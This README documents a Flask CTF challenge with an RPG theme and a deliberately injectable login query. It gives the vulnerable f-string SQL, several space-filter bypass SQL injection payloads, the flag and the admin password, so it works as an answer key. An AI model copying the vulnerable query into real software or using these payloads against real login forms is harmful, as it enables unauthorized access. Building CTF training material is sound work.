# King Webtech RPG CTF Challenge

A Flask-based CTF challenge featuring an RPG-style dialog interface with an intentional SQL injection vulnerability.

## Challenge Description

Players encounter King Webtech, a legendary web developer who defeated 30 opponents to become champion. Through an RPG dialog sequence, players must identify themselves to continue. The challenge requires exploiting a boolean-based SQL injection vulnerability to access the admin account and retrieve the flag.

## Features

- 🎮 RPG-style dialog interface with character artwork
- 🎨 Premium dark fantasy theme with glassmorphism effects
- 🔓 Intentional SQL injection vulnerability (boolean-based blind SQLi)
- 🚩 Flag: `THPCTF{5eJAraH_k!n6MeLAWAn_30oR4N9}`

## Installation

### Method 1: Docker (Recommended)

```bash
# Quick deploy
./deploy.sh

# Or manually
docker-compose up -d
```

The application will be available at `http://localhost:5000`

### Method 2: Local Python

```bash
# Install dependencies
pip install -r requirements.txt

# Run the application
python app.py
```

The application will be available at `http://localhost:5000`

## Challenge Flow

1. **RPG Dialog**: Player encounters King Webtech and experiences a dialog sequence
2. **Authentication Required**: After dialog, player must login to continue
3. **Two Paths**:
   - **Regular User**: Register → Login → Get rejected by King Webtech
   - **Admin Access**: Exploit SQL injection → Access admin account → Receive flag

## Vulnerability Details

The login endpoint contains an intentional SQL injection vulnerability:

```python
query = f"SELECT * FROM users WHERE username = '{username}' AND password = '{password}'"
```

Players can exploit this using boolean-based blind SQL injection techniques to bypass authentication.

### Challenge Twist: Space Filter

The application **rejects any input containing space characters**, making basic SQL injection payloads fail. Players must use bypass techniques:

#### Bypass Techniques

1. **Comment-based bypass** (recommended):
   - `admin'/**/OR/**/'1'='1'/**/--+`
   - `admin'/**/--+`

2. **Tab character** (`%09` URL-encoded):
   - `admin'%09OR%09'1'='1'%09--%09`

3. **Newline/Carriage Return** (`%0a`, `%0d`):
   - `admin'%0aOR%0a'1'='1'%0a--%0a`

### Example Working Payloads (No Spaces)

- `admin'OR'1'='1'--+`
- `admin'/**/OR/**/'1'='1'/**/--+`
- `admin'--+`
- `'OR'1'='1'--+`

## Admin Credentials

- Username: `admin`
- Password: `FaUzAANJuara1LKS`

## Security Warning

⚠️ **FOR CTF/EDUCATIONAL USE ONLY** ⚠️

This application intentionally contains security vulnerabilities and should NEVER be deployed in a production environment or exposed to the internet without proper sandboxing.

## File Structure

```
web2/
├── app.py                 # Main Flask application
├── requirements.txt       # Python dependencies
├── ctf.db                # SQLite database (auto-created)
├── static/
│   ├── style.css         # RPG-themed styling
│   └── king.jpg          # King Webtech character image
└── templates/
    ├── index.html        # RPG dialog landing page
    ├── login.html        # Login/Register page
    ├── admin.html        # Admin success page (shows flag)
    └── rejected.html     # Regular user rejection page
```

## Technologies Used

- **Backend**: Flask 3.0.0, SQLite3
- **Frontend**: HTML5, CSS3, Vanilla JavaScript
- **Design**: Custom dark fantasy theme with glassmorphism
- **Fonts**: Google Fonts (Cinzel, Inter)
